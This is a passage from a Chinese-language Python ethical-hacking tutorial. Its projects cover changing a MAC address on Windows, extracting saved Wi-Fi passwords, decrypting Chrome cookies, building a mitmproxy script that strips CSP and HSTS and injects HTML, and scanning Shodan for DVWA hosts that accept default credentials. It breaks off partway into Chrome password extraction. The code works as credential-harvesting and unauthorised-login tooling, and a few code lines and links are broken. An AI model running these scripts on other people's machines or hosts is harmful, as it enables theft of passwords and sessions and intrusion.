        choice = int(input("Please choose the interface you want to change the MAC address:"))
        # 返回用户选择的适配器的 MAC 地址和传输名称，我们稍后将使用它们
        # 通过 reg QUERY 命令来搜索我们的适配器
        return connected_adapters_mac[choice]
    except:
        # 如果由于某种原因发生错误，则退出脚本
        print("Not a valid choice, quitting...")
        exit()
```

现在，让我们创建用于更改给定适配器传输名称的 MAC 地址的函数，该传输名称是从 `getmac` 命令中提取的：

```python
def change_mac_address(adapter_transport_name, new_mac_address):
    # 使用 reg QUERY 命令从注册表中获取可用的适配器
    output = subprocess.check_output(f"reg QUERY " + network_interface_reg_path.replace("", "")).decode()
    for interface in re.findall(rf"{network_interface_reg_path}\d+", output):
        # 获取适配器索引
        adapter_index = int(interface.split("")[-1])
        interface_content = subprocess.check_output(f"reg QUERY {interface.strip()}").decode()
        if adapter_transport_name in interface_content:
            # 如果在 reg QUERY 命令的输出中找到了适配器的传输名称
            # 那么这就是我们要找的适配器
            # 使用 reg ADD 命令更改 MAC 地址
            changing_mac_output = subprocess.check_output(f"reg add {interface} /v NetworkAddress /d {new_mac_address} /f").decode()
            # 打印命令输出
            print(changing_mac_output)
            # 任务完成，跳出循环
            break
    # 返回已更改 MAC 地址的适配器索引
    return adapter_index
```

`change_mac_address()` 函数使用 Windows 上的 `reg QUERY` 命令来查询我们在脚本开头指定的 `network_interface_reg_path`，它将返回所有可用适配器的列表，我们通过传输名称来区分目标适配器。

找到目标网络接口后，我们使用 `reg add` 命令在注册表中添加一个新的 `NetworkAddress` 条目，指定新的 MAC 地址。该函数还返回适配器索引，我们稍后在 `wmic` 命令中会用到。

当然，添加新的注册表条目后，MAC 地址的更改不会立即生效。我们需要禁用适配器，然后再次启用它。以下函数实现了这一功能：

```python
def disable_adapter(adapter_index):
    # 使用 wmic 命令禁用我们的适配器，以便 MAC 地址的更改能够生效
    disable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call disable").decode()
    return disable_output
```

```python
def enable_adapter(adapter_index):
    # 使用 wmic 命令启用我们的适配器，以便 MAC 地址的更改能够生效
    enable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call enable").decode()
    return enable_output
```

`wmic` 命令需要适配器的系统编号，幸运的是，我们可以从之前的 `change_mac_address()` 函数中获取它。

我们完成了！让我们编写主代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Windows MAC changer")
    parser.add_argument("-r", "--random", action="store_true",
                        help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()
    if args.random:
        # 如果设置了 random 参数，则生成一个随机 MAC 地址
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # 如果设置了 mac 参数，则在清理后使用它
        new_mac_address = clean_mac(args.mac)

    connected_adapters_mac = get_connected_adapters_mac_address()
    old_mac_address, target_transport_name = get_user_adapter_choice(connected_adapters_mac)
    print("[*] Old MAC address:", old_mac_address)
    adapter_index = change_mac_address(target_transport_name,
                                       new_mac_address)
    print("[+] Changed to:", new_mac_address)
    disable_adapter(adapter_index)
    print("[+] Adapter is disabled")
    enable_adapter(adapter_index)
    print("[+] Adapter is enabled again")
```

由于网络接口选择是在运行脚本后提示的（当检测到两个或更多接口时），我们不必添加接口参数。

主代码很简单：

- 我们使用 `get_connected_adapters_mac_address()` 函数获取所有已连接的适配器。
- 我们从用户处获取输入，以确定要操作哪个适配器。
- 我们使用 `change_mac_address()` 函数更改给定适配器传输名称的 MAC 地址。
- 我们分别使用 `disable_adapter()` 和 `enable_adapter()` 函数禁用并启用适配器，以便 MAC 地址的更改生效。

好了，脚本编写完成。在尝试之前，你必须确保以管理员身份运行。我将脚本命名为 `mac_address_changer_windows.py`：

```
$ python mac_address_changer_windows.py --help
```

输出：

```
usage: mac_address_changer_windows.py [-h] [-r] [-m MAC]

Python Windows MAC changer

optional arguments:
  -h, --help            show this help message and exit
  -r, --random          Whether to generate a random MAC address
  -m MAC, --mac MAC     The new MAC you want to change to
```

让我们尝试使用随机 MAC 地址：

```
$ python mac_address_changer_windows.py --random
```

输出：

```
#0: EE-9C-BC-AA-AA-AA, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: EE-9C-BC-AA-AA-AA
The operation completed successfully.

[+] Changed to: 5A8602E9CF3D

[+] Adapter is disabled

[+] Adapter is enabled again
```

系统提示我选择适配器，我选择了第一个，MAC 地址已更改为随机 MAC 地址。让我们使用 `getmac` 命令确认：

```
$ getmac
```

输出：

```
Physical Address  Transport Name
==================================
5A-86-02-E9-CF-3D  \Device\Tcpip_{0104C4B7-C06C-4062-AC09-9F9B977F2A55}
02-00-4C-4F-4F-50 \Device\Tcpip_{DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
```

操作确实成功了！让我们尝试使用指定的 MAC 地址：

```
$ python mac_address_changer_windows.py -m EE:DE:AD:BE:EF:EE
```

输出：

```
#0: 5A-86-02-E9-CF-3D, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: 5A-86-02-E9-CF-3D
The operation completed successfully.

[+] Changed to: EEDEADBEEFEE

[+] Adapter is disabled

[+] Adapter is enabled again
```

## 结论

太棒了！在本教程中，你已经学会了如何在任何 Linux 或 Windows 机器上制作一个 MAC 地址更改器。

如果你没有安装 `ifconfig` 命令，你需要在 Debian/Ubuntu 上通过 `apt install net-tools` 或在 Fedora/CentOS 上通过 `yum install net-tools` 来安装它。

## 项目 5：使用 Python 提取已保存的 WiFi 密码

学习如何使用 Python 提取保存在你的机器（无论是 Windows 还是 Linux）中的 Wi-Fi 密码，而无需安装任何第三方库。

你可能已经知道，Wi-Fi 用于在不同地点连接多个网络，你的机器肯定有一种方法将 Wi-Fi 密码存储在某个地方，这样下次连接时，你就不必重新输入了。

在本教程中，你将学习如何编写一个快速的 Python 脚本，以提取 Windows 或 Linux 机器中保存的 Wi-Fi 密码。

我们不需要安装任何第三方库，因为我们将使用 Windows 中的 `netsh` 和 Linux 中的 `NetworkManager` 文件夹进行交互。导入库：

```
import subprocess
import os
import re
from collections import namedtuple
import configparser
```

### 在 Windows 上获取 Wi-Fi 密码

在 Windows 上，要获取所有 Wi-Fi 名称（ssids），我们使用 `netsh wlan show profiles` 命令，下面的函数使用 `subprocess` 调用该命令并将其解析为 Python：

```python
def get_windows_saved_ssids():
    """Returns a list of saved SSIDs in a Windows machine using netsh command"""
    # get all saved profiles in the PC
    output = subprocess.check_output("netsh wlan show profiles").decode()
    ssids = []
    profiles = re.findall(r"All User Profile\s(.*)", output)
    for profile in profiles:
        # for each SSID, remove spaces and colon
        ssid = profile.strip().strip(":").strip()
        # add to the list
        ssids.append(ssid)
    return ssids
```

我们使用正则表达式来查找网络配置文件。接下来，我们可以使用 `show profile [ssid] key=clear` 来获取该网络的密码：

```python
def get_windows_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Windows machine, this function extracts data using netsh
    command in Windows
    Args:
        verbose (int, optional): whether to print saved profiles real-time. Defaults to 1.
    Returns:
        [list]: list of extracted profiles, a profile has the fields ["ssid", "ciphers", "key"]
    """
    ssids = get_windows_saved_ssids()
    Profile = namedtuple("Profile", ["ssid", "ciphers", "key"])
    profiles = []
    for ssid in ssids:
        ssid_details = subprocess.check_output(f"""netsh wlan show profile "{ssid}" key=clear""").decode()
        # get the ciphers
        ciphers = re.findall(r"Cipher\s(.*)", ssid_details)
        # clear spaces and colon
        ciphers = "/".join([c.strip().strip(":").strip() for c in ciphers])
        # get the Wi-Fi password
        key = re.findall(r"Key Content\s(.*)", ssid_details)
        # clear spaces and colon
        try:
            key = key[0].strip().strip(":").strip()
        except IndexError:
            key = "None"
        profile = Profile(ssid=ssid, ciphers=ciphers, key=key)
        if verbose >= 1:
            print_windows_profile(profile)
        profiles.append(profile)
    return profiles

def print_windows_profile(profile):
    """Prints a single profile on Windows"""
    print(f"{profile.ssid:25}{profile.ciphers:15}{profile.key:50}")
```

首先，我们调用 `get_windows_saved_ssids()` 来获取我们之前连接过的所有 SSID，然后初始化我们的 `namedtuple` 以包含 `ssid`、`ciphers` 和 `key`。我们为每个提取的 SSID 调用 `show profile [ssid] key=clear`，解析 `ciphers` 和 `key`（密码），并使用简单的 `print_windows_profile()` 函数打印它。

现在让我们调用这个函数：

```python
def print_windows_profiles(verbose):
    """Prints all extracted SSIDs along with Key on Windows"""
    print("SSID             CIPHER(S)    KEY")
    print("-"*50)
    get_windows_saved_wifi_passwords(verbose)
```

因此 `print_windows_profiles()` 打印所有 SSID 以及密码和密钥（密码）。

### 在 Linux 上获取 Wi-Fi 密码

在 Linux 上，情况有所不同，在 `/etc/NetworkManager/system-connections/` 目录中，所有先前连接的网络都以 INI 文件的形式存放在这里，我们只需读取这些文件并以漂亮的格式打印出来：

```python
def get_linux_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Linux machine, this function
    extracts data in the
    `/etc/NetworkManager/system-connections/` directory
    Args:
        verbose (int, optional): whether to print saved profiles real-time.
        Defaults to 1.
    Returns:
        [list]: list of extracted profiles, a profile has the fields ["ssid", "auth-alg",
        "key-mgmt", "psk"]
    """
    network_connections_path = "/etc/NetworkManager/system-connections/"
    fields = ["ssid", "auth-alg", "key-mgmt", "psk"]
    Profile = namedtuple("Profile", [f.replace("-", "_") for f in fields])
    profiles = []
    for file in os.listdir(network_connections_path):
        data = { k.replace("-", "_"): None for k in fields }
        config = configparser.ConfigParser()
        config.read(os.path.join(network_connections_path, file))
        for _, section in config.items():
            for k, v in section.items():
                if k in fields:
                    data[k.replace("-", "_")] = v
        profile = Profile(**data)
        if verbose >= 1:
            print_linux_profile(profile)
        profiles.append(profile)
    return profiles

def print_linux_profile(profile):
    """Prints a single profile on Linux"""
    print(f"{str(profile.ssid):25} {str(profile.auth_alg):5} {str(profile.key_mgmt):10} {str(profile.psk):50}")
```

如前所述，我们使用 `os.listdir()` 列出该目录中的所有文件，然后使用 `configparser` 读取 INI 文件，并遍历各项，如果我们找到感兴趣的字段，就将其包含在我们的数据中。

还有其他信息，但我们只关注 `SSID`、`auth-alg`、`key-mgmt` 和 `psk`（密码）。接下来，让我们调用函数：

```python
def print_linux_profiles(verbose):
    """Prints all extracted SSIDs along with Key (PSK) on Linux"""
    print("SSID                AUTH KEY-MGMT  PSK")
    print("-"*50)
```

## 项目6：使用Python提取Chrome浏览器Cookie

学习如何在你的Windows机器上使用Python提取并解密Google Chrome浏览器保存的Cookie。

你可能已经知道，Chrome浏览器会在你的本地机器上保存大量浏览数据。毫无疑问，最危险的是能够[从Chrome中提取并解密密码](https://www.thepythoncode.com/article/extract-passwords-from-chrome-python)。此外，另一个有趣的存储数据是Cookie。然而，大多数Cookie的值都是加密的。

在本教程中，你将学习如何在你的Windows机器上使用Python提取Chrome Cookie并对其进行解密。

**相关：** [如何在Python中提取Chrome密码](https://www.thepythoncode.com/article/extract-passwords-from-chrome-python)。

首先，让我们安装所需的库：

```
$ pip3 install pycryptodome pypiwin32
```

打开一个新的Python文件并导入必要的模块：

```
import os
import json
import base64
import sqlite3
import shutil
from datetime import datetime, timedelta
import win32crypt # pip install pypiwin32
from Crypto.Cipher import AES # pip install pypiryptodome
```

以下是两个方便的函数，它们将在后续提取Cookie时帮助我们（摘自[Chrome密码提取教程](https://www.thepythoncode.com/article/extract-passwords-from-chrome-python)）：

```
python
def get_chrome_datetime(chromedate):
    """Return a `datetime.datetime` object from a chrome format datetime
    Since `chromedate` is formatted as the number of microseconds since
    January, 1601"""
    if chromedate != 86400000000 and chromedate:
        try:
            return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)
        except Exception as e:
            print(f"Error: {e}, chromedate: {chromedate}")
            return chromedate
    else:
        return ""
```

```
python
def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
        local_state = json.loads(local_state)

    # decode the encryption key from Base64
    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    # remove 'DPAPI' str
    key = key[5:]
    # return decrypted key that was originally encrypted
    # using a session key derived from current user's logon credentials
    # doc: http://timgolden.me.uk/pywin32-docs/win32crypt.html
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
```

`get_chrome_datetime()` 函数将Chrome格式的日期时间转换为Python的datetime格式。

`get_encryption_key()` 提取并解码用于加密Cookie的AES密钥，该密钥以JSON格式存储在 `"%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Local State"` 文件中。

```
def decrypt_data(data, key):
    try:
        # get the initialization vector
        iv = data[3:15]
        data = data[15:]
        # generate cipher
        cipher = AES.new(key, AES.MODE_GCM, iv)
        # decrypt password
        return cipher.decrypt(data)[:-16].decode()
    except:
        try:
            return str(win32crypt.CryptUnprotectData(data, None, None, None, 0)[1])
        except:
            # not supported
            return ""
```

上述函数接受数据和 [AES](https://en.wikipedia.org/wiki/Advanced_Encryption_Standard) 密钥作为参数，并使用密钥解密数据并返回。

现在我们已经准备好了所有需要的东西，让我们深入主函数：

```
def main():
    # local sqlite Chrome cookie database path
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData",
    "Local",
    "Google", "Chrome", "User Data", "Default", "Network", "Cookies")
    # the file to current directory
    # as the database will be locked if chrome is currently open
    filename = "Cookies.db"
    if not os.path.isfile(filename):
        # file when does not exist in the current directory
        shutil.file(db_path, filename)
```

包含Cookie数据的文件位于 `db_path` 变量定义的位置，我们需要将其复制到当前目录，因为当Chrome浏览器打开时，数据库会被锁定。

连接到SQLite数据库：

```
# connect to the database
db = sqlite3.connect(filename)
# ignore decoding errors
db.text_factory = lambda b: b.decode(errors="ignore")
cursor = db.cursor()
# get the cookies from `cookies` table
cursor.execute("""
    SELECT host_key, name, value, creation_utc, last_access_utc,
    expires_utc, encrypted_value
    FROM cookies""")
# you can also search by domain, e.g bbc.com
# cursor.execute("""
# SELECT host_key, name, value, creation_utc, last_access_utc,
# expires_utc, encrypted_value
# FROM cookies
# WHERE host_key like '%bbc.com%''''")
```

连接到数据库后，我们忽略解码错误（以防万一），然后使用 `cursor.execute()` 函数查询cookies表以获取此文件中存储的所有Cookie。你也可以按域名过滤Cookie，如注释代码所示。

现在让我们获取AES密钥，遍历cookies表的行并解密所有加密数据：

```
# get the AES key
key = get_encryption_key()
for host_key, name, value, creation_utc, last_access_utc, expires_utc, encrypted_value in cursor.fetchall():
    if not value:
        decrypted_value = decrypt_data(encrypted_value, key)
    else:
        # already decrypted
        decrypted_value = value
    print(f"""
    Host: {host_key}
    Cookie name: {name}
    Cookie value (decrypted): {decrypted_value}
    Creation datetime (UTC): {get_chrome_datetime(creation_utc)}
    Last access datetime (UTC): {get_chrome_datetime(last_access_utc)}
    Expires datetime (UTC): {get_chrome_datetime(expires_utc)}
    ========================================
    """)
    # update the cookies table with the decrypted value
    # and make session cookie persistent
    cursor.execute("""
    UPDATE cookies SET value = ?, has_expires = 1, expires_utc = 9999999999999999, is_persistent = 1, is_secure = 0
    WHERE host_key = ?
    AND name = ?""", (decrypted_value, host_key, name))
# commit changes
db.commit()
# close connection
db.close()
```

我们使用之前定义的 `decrypt_data()` 函数来解密 `encrypted_value` 列，打印结果并将 `value` 列设置为解密后的数据。我们还通过将 `is_persistent` 设置为1来使Cookie持久化，并将 `is_secure` 设置为0以表示它不再被加密。

最后，让我们调用主函数：

```
if __name__ == "__main__":
    main()
```

一旦你执行该脚本，它将打印出存储在Chrome浏览器中的所有Cookie，包括加密的Cookie，以下是结果示例：

```
======================================================================
Host: www.example.com
Cookie name: _fakecookiename
Cookie value (decrypted): jLzIxkuEGJbygTHWAsNQRXUaieDFplZP
Creation datetime (UTC): 2021-01-16 04:52:35.794367
Last access datetime (UTC): 2021-03-21 10:05:41.312598
```

过期时间（UTC）：2022-03-21 09:55:48.758558

========================================

## 结论

太棒了，现在你知道如何提取你的 Chrome 浏览器 Cookie 并在 Python 中使用它们了。

为了保护自己免受此类风险，我们可以简单地清除 Chrome 浏览器中的所有 Cookie，或者在原始 Cookies 文件中使用 SQL 的 `DELETE` 命令来删除 Cookie。

另一个替代解决方案是使用**无痕模式**。在这种情况下，Chrome 浏览器不会保存浏览历史记录、Cookie、网站数据或用户输入的任何信息。

此外，你也可以使用相同的方法[提取和解密 Chrome 密码](https://www.google.com)，[本教程](https://www.google.com)展示了如何操作。

但值得注意的是，如果你想直接在 Python 中使用你的 Cookie 而无需像我们这里这样提取它们，有一个[很酷的库](https://www.google.com)可以帮助你做到这一点。

> **免责声明**：*请在你自己的机器或你有权限访问的机器上运行此 Python 脚本，否则，我们不对任何误用承担任何责任。*

## 项目 7：用 Python 制作一个 HTTP 代理

学习如何使用 mitmproxy 框架用 Python 构建 HTTP 代理。

[网络代理](https://en.wikipedia.org/wiki/Proxy_server)服务器是一种中间网络服务，用户可以连接到它，它将用户的流量转发到其他服务器。代理服务器可以有不同类型，列举一些如下：

- **反向代理**：隐藏你试图连接的服务器地址的代理。除了明显的安全用例外，它们通常用于执行负载均衡任务（由反向代理决定将请求转发给哪个服务器）和缓存。流行的反向代理有 [HAProxy](https://www.haproxy.org/)、[Nginx](https://www.nginx.com/) 和 [Squid](http://www.squid-cache.org/)。
- **透明代理**：这些代理将你的数据转发到服务器，不提供任何匿名性，它们仍然会用代理的 IP 地址更改数据包的源 IP。它们可用于在企业网络上实施防病毒或互联网过滤，也可用于规避基于源 IP 的简单封锁。
- **匿名代理**：这些代理向目标服务器隐藏你的身份，主要用于匿名。

按协议划分，代理也可以使用多种协议来实现其功能，最流行的有：

- **HTTP 代理**：HTTP 协议支持代理服务器，CONNECT 方法用于请求代理服务器与远程服务器建立隧道。
- **Socks 代理**：Socks 协议使用 [Kerberos](https://web.mit.edu/kerberos/) 进行身份验证，也广泛用于代理。

**相关**：[如何在 Python 中使用代理轮换 IP 地址](https://www.digitalocean.com/community/tutorials/how-to-use-proxies-to-rotate-ip-addresses-in-python)。

[Mitmproxy](https://mitmproxy.org/) 是一个现代的、开源的 HTTP/HTTPS 代理，它提供了广泛的功能、一个命令行工具、一个 Web 界面以及一个用于脚本编写的 Python API。在本教程中，我们将使用它来实现一个代理，该代理会向我们访问的特定网站添加 HTML 和 Javascript 代码，我们还将使其同时适用于 HTTP 和 HTTPS。

首先，我们需要安装 `mitmproxy`，在基于 Debian 的系统上可以通过以下命令轻松完成：

```
$ sudo apt install mitmproxy
```

虽然强烈建议你使用 Linux 机器进行操作，但你也可以在 [mitmproxy 官方网站](https://mitmproxy.org/)上将 `mitmproxy` 安装在 Windows 上。

在本教程中，我们将编写一个简单的代理，它会向我们访问的某些页面添加一个覆盖层，通过向 HTTP 响应添加覆盖层 HTML 代码来阻止用户点击页面上的任何内容。

以下是代理的代码：

```
OVERLAY_HTML = b"<img style='z-index:10000;width:100%;height:100%;top:0;left:0;position:fixed;opacity:0.5' src='https://cdn.winknews.com/wp-content/uploads/2019/01/Police-lights.-Photo-via-CBS-News..jpg' />"
OVERLAY_JS = b"<script>alert('You can\'t click anything on this page');</script>"
```

```
def remove_header(response, header_name):
    if header_name in response.headers:
        del response.headers[header_name]
```

```
def response(flow):
    # 移除安全头（如果存在）
    remove_header(flow.response, "Content-Security-Policy")
    remove_header(flow.response, "Strict-Transport-Security")
    # 如果 content-type 类型不可用，则忽略
    if "content-type" not in flow.response.headers:
        return
    # 如果是 HTML 且响应代码为 200 OK，则注入覆盖层代码片段（HTML 和 JS）
    if "text/html" in flow.response.headers["content-type"] and flow.response.status_code == 200:
        flow.response.content += OVERLAY_HTML
        flow.response.content += OVERLAY_JS
```

该脚本检查响应是否包含 HTML 数据，并且响应代码为 `200 OK`，如果是这种情况，它会将 HTML 和 Javascript 代码添加到页面中。

[内容安全策略 (CSP)](https://en.wikipedia.org/wiki/Content_Security_Policy) 是一个指示浏览器仅从特定来源加载脚本的头部，我们移除它以便能够注入内联脚本或从不同来源加载脚本。

[HTTP 严格传输安全 (HSTS) 头](https://en.wikipedia.org/wiki/HTTP_Strict_Transport_Security)告诉浏览器将来只通过 HTTPS 连接到此网站，如果浏览器收到此头部，在访问此网站时将无法进行中间人攻击，直到 HSTS 规则过期。

我们将上述脚本保存为 proxy.py 并通过 mitmproxy 命令执行：

```
$ mitmproxy --ignore '^(?!duckduckgo\.com)' -s proxy.py
```

`--ignore` 标志告诉 mitmproxy 不要代理除 `duckduckgo.com` 之外的任何域名（否则，当获取任何跨域资源时，证书将无效，这可能会破坏网页），[正则表达式](https://en.wikipedia.org/wiki/Regular_expression)是一个负向先行断言。

现在代理监听地址 `localhost:8080`，我们必须告诉我们的浏览器使用它，或者在 Linux 中使用 `iptables` 工具透明地将流量重定向到它。

在 Firefox 浏览器中，可以从网络设置中完成：

![](img/ce56e3401d1cf59e9d69052094d3d98b_56_0.png)

但如果我们想让代理为系统中的每个应用程序工作，我们将不得不使用 `iptables`（在 Linux 系统的情况下）将所有 TCP 流量重定向到我们的代理：

```
$ iptables -t nat -A OUTPUT -p tcp --match multiport --dports 80,443 -j REDIRECT --to-ports 8080
```

现在打开你的浏览器并访问 `duckduckgo.com`。当然，如果该网站使用 HTTPS（它确实使用），我们会收到证书警告，因为 mitmproxy 生成自己的证书以修改 HTML 代码：

![](img/ce56e3401d1cf59e9d69052094d3d98b_57_0.png)

但如果该站点尚未预加载到 HSTS 预加载列表中（如果是这种情况，浏览器将不允许绕过警告），我们可以继续访问该页面：

![](img/ce56e3401d1cf59e9d69052094d3d98b_57_1.png)

如你所见，我们将无法在网站上执行任何操作，因为注入的 HTML 覆盖层阻止了我们，你也可以通过运行以下 `curl` 命令来检查你的代理是否确实工作：

```
$ curl -x http://127.0.0.1:8080/ -k https://duckduckgo.com/
```

如果它正常工作，你将在最后看到注入的代码，如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_58_0.png)

## 结论

请注意，该脚本可用于 mitmproxy 支持的不同代理模式，包括常规、透明、socks5、反向和上游代理。

Mitmproxy 不仅限于作为 HTTP 代理，我们还可以以非常相似的方式代理 websocket 数据，甚至原始 TCP 数据。

## 项目 8：在 Python 中使用 Shodan API

学习如何使用 Shodan API 创建一个脚本，使用 Python 搜索公共易受攻击的服务器、物联网设备、发电厂等等。

公共 IP 地址在互联网上被路由，这意味着任何拥有公共 IP 的主机都可以与任何其他连接到互联网且没有防火墙过滤出站流量的主机建立连接，并且由于 [IPv4](https://en.wikipedia.org/wiki/IPv4) 仍然是互联网上使用的主要协议，因此爬取整个互联网是可能且在当今是可行的。

有许多平台提供互联网扫描服务，列举一些：[Shodan](https://www.shodan.io/)、[Censys](https://censys.io/) 和 [ZoomEye](https://www.zoomeye.org/)。使用这些服务，我们可以扫描互联网以查找运行给定服务的设备，我们可以找到监控摄像头、工业控制系统（如发电厂）、服务器、物联网设备等等。

这些服务通常提供 API，允许程序员充分利用其扫描结果，产品经理也使用它们来检查补丁应用程序，并了解与竞争对手的市场份额概况，安全研究人员也使用它们来查找易受攻击的主机并创建关于漏洞影响的报告。

在本教程中，我们将探讨[使用 Python 的 Shodan API](https://shodan.readthedocs.io/en/latest/) 及其一些实际用例。

Shodan 是迄今为止最流行的物联网搜索引擎，它创建于 2009 年，具有用于手动探索数据的 Web 界面，以及用于最流行编程语言（包括 Python、Ruby、Java 和 C#）的 REST API 和库。

使用 Shodan 的大多数功能需要 Shodan 会员资格，在撰写本文时，终身升级费用为 49 美元，学生、教授和 IT 人员免费，更多信息请参阅[此页面](https://account.shodan.io/register)。

一旦你成为会员，你就可以手动探索数据，让我们尝试查找未受保护的 Axis 安防摄像头：

正如你所见，这个搜索引擎功能相当强大，尤其是配合搜索过滤器使用时。如果你想测试更多酷炫的查询，我们推荐查看[这个精彩的Shodan搜索查询列表](https://www.shodan.io/)。

现在，让我们尝试使用Shodan API。首先，我们导航到我们的账户以获取API密钥。

要开始使用Python，我们需要安装[shodan库](https://shodan.readthedocs.io/en/latest/)：

```bash
pip3 install shodan
```

本教程中我们将使用的示例是编写一个脚本，用于搜索仍然使用默认凭据的[DVWA](https://github.com/digininja/DVWA)（Damn Vulnerable Web Application）实例并报告它们。

DVWA是一个开源项目，旨在用于安全测试。它是一个设计上就存在漏洞的Web应用程序。用户需要将其部署在自己的机器上使用。我们将尝试在互联网上找到已经部署好的实例，以便无需安装即可使用。

搜索DVWA实例的方法应该有很多，但我们选择使用标题进行搜索，因为它最直接。

手动执行此任务的难点在于，大多数实例的登录凭据应该已经被更改。因此，要找到可访问的DVWA实例，有必要在每个检测到的实例上尝试默认凭据。我们将用Python来完成这项工作：

```python
import shodan
import time
import requests
import re

# your shodan API key
SHODAN_API_KEY = '<YOUR_SHODAN_API_KEY_HERE>'
api = shodan.Shodan(SHODAN_API_KEY)
```

现在，让我们编写一个函数来查询Shodan的一页结果。一页最多可以包含100个结果。为了安全起见，我们添加了一个循环。如果出现网络或API错误，我们会持续重试，每次间隔几秒，直到成功：

```python
# requests a page of data from shodan
def request_page_from_shodan(query, page=1):
    while True:
        try:
            instances = api.search(query, page=page)
            return instances
        except shodan.APIError as e:
            print(f"Error: {e}")
            time.sleep(5)
```

让我们定义一个函数，它接受一个主机并检查凭据`admin:password`（DVWA的默认凭据）是否有效。这与Shodan库无关。我们将使用requests库来提交凭据并检查结果：

```python
# Try the default credentials on a given instance of DVWA, simulating a real
# user trying the credentials
# visits the login.php page to get the CSRF token, and tries to login with
# admin:password
def has_valid_credentials(instance):
    sess = requests.Session()
    proto = ('ssl' in instance) and 'https' or 'http'
    try:
        res = sess.get(f"{proto}://{instance['ip_str']}:{instance['port']}/login.php", verify=False)
    except requests.exceptions.ConnectionError:
        return False
    if res.status_code != 200:
        print("[-] Got HTTP status code {res.status_code}, expected 200")
        return False
    # search the CSRF token using regex
    token = re.search(r"user_token' value='([0-9a-f]+)'", res.text).group(1)
    res = sess.post(
        f"{proto}://{instance['ip_str']}:{instance['port']}/login.php",
        f"username=admin&password=password&user_token={token}&Login=Login",
        allow_redirects=False,
        verify=False,
        headers={'Content-Type': 'application/x-www-form-urlencoded'}
    )
    if res.status_code == 302 and res.headers['Location'] == 'index.php':
        # Redirects to index.php, we expect an authentication success
        return True
    else:
        return False
```

上述函数向DVWA登录页面发送GET请求以获取`user_token`，然后发送一个包含默认用户名、密码和[CSRF令牌](https://en.wikipedia.org/wiki/Cross-site_request_forgery)的POST请求，接着检查认证是否成功。

让我们编写一个函数，它接受一个查询，遍历Shodan搜索结果中的每一页，并对每一页上的每个主机调用`has_valid_credentials()`函数：

```python
# Takes a page of results, and scans each of them, running has_valid_credentials
def process_page(page):
    result = []
    for instance in page['matches']:
        if has_valid_credentials(instance):
            print(f"[+] valid credentials at : {instance['ip_str']}:{instance['port']}")
            result.append(instance)
    return result

# searches on shodan using the given query, and iterates over each page of the results
def query_shodan(query):
    print("[*] querying the first page")
    first_page = request_page_from_shodan(query)
    total = first_page['total']
    already_processed = len(first_page['matches'])
    result = process_page(first_page)
    page = 2
    while already_processed < total:
        # break just in your testing, API queries have monthly limits
        break
        print("querying page {page}")
        page = request_page_from_shodan(query, page=page)
        already_processed += len(page['matches'])
        result += process_page(page)
        page += 1
    return result

# search for DVWA instances
res = query_shodan('title:dvwa')
print(res)
```

通过利用多线程来加速扫描，我们可以显著改进这一点，因为我们可以并行检查主机。查看[这个教程](this tutorial)可能会对你有所帮助。

以下是脚本的输出：

正如你所见，这个Python脚本可以工作，并报告了DVWA实例上使用默认凭据的主机。

## 结论

扫描使用默认凭据的DVWA实例可能不是最有用的例子，因为该应用程序在设计上就是脆弱的，而且大多数使用它的人并没有更改他们的凭据。

然而，使用Shodan API非常强大，上面的例子突出了如何通过代码遍历扫描结果并处理每一个结果。搜索API是最受欢迎的，但Shodan也支持按需扫描、网络监控等。你可以查看[API参考文档](https://shodan.readthedocs.io/)了解更多详情。

> **免责声明：** 我们不鼓励你进行非法活动。能力越大，责任越大。使用Shodan并不违法，但对路由器和服务进行暴力破解凭据是违法的，我们对API或我们提供的Python代码的任何滥用不承担任何责任。

## 项目9：使用Python提取Chrome密码

学习如何使用Python，借助sqlite3和其他模块，提取并解密Google Chrome浏览器保存的密码。

能够提取最流行浏览器中保存的密码是[取证](https://example.com/forensics)中一项有用且便捷的任务，因为Chrome将密码本地保存在[sqlite数据库](https://example.com/sqlite)中。然而，手动操作可能非常耗时。

由于[Chrome](https://example.com/chrome)将大量浏览数据本地保存在你的磁盘上，在本教程中，我们将编写Python代码来提取Windows机器上Chrome中保存的密码。我们还将编写一个快速脚本来保护自己免受此类攻击。

首先，让我们安装所需的库：

```bash
pip3 install pycryptodome pypiwin32
```

打开一个新的Python文件，并导入必要的模块：

```python
import os
import json
import base64
import sqlite3
import win32crypt
from Crypto.Cipher import AES
import shutil
from datetime import timezone, datetime, timedelta
```

在直接提取Chrome密码之前，我们需要定义一些有用的函数，这些函数将在主函数中帮助我们：

```python
def get_chrome_datetime(chromedate):
    """Return a `datetime.datetime` object from a chrome format datetime
    Since `chromedate` is formatted as the number of microseconds since
    January, 1601"""
    return datetime(1601, 1, 1) + timedelta(microseconds=chromedate)

def get_encryption_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = f.read()
        local_state = json.loads(local_state)

    # decode the encryption key from Base64
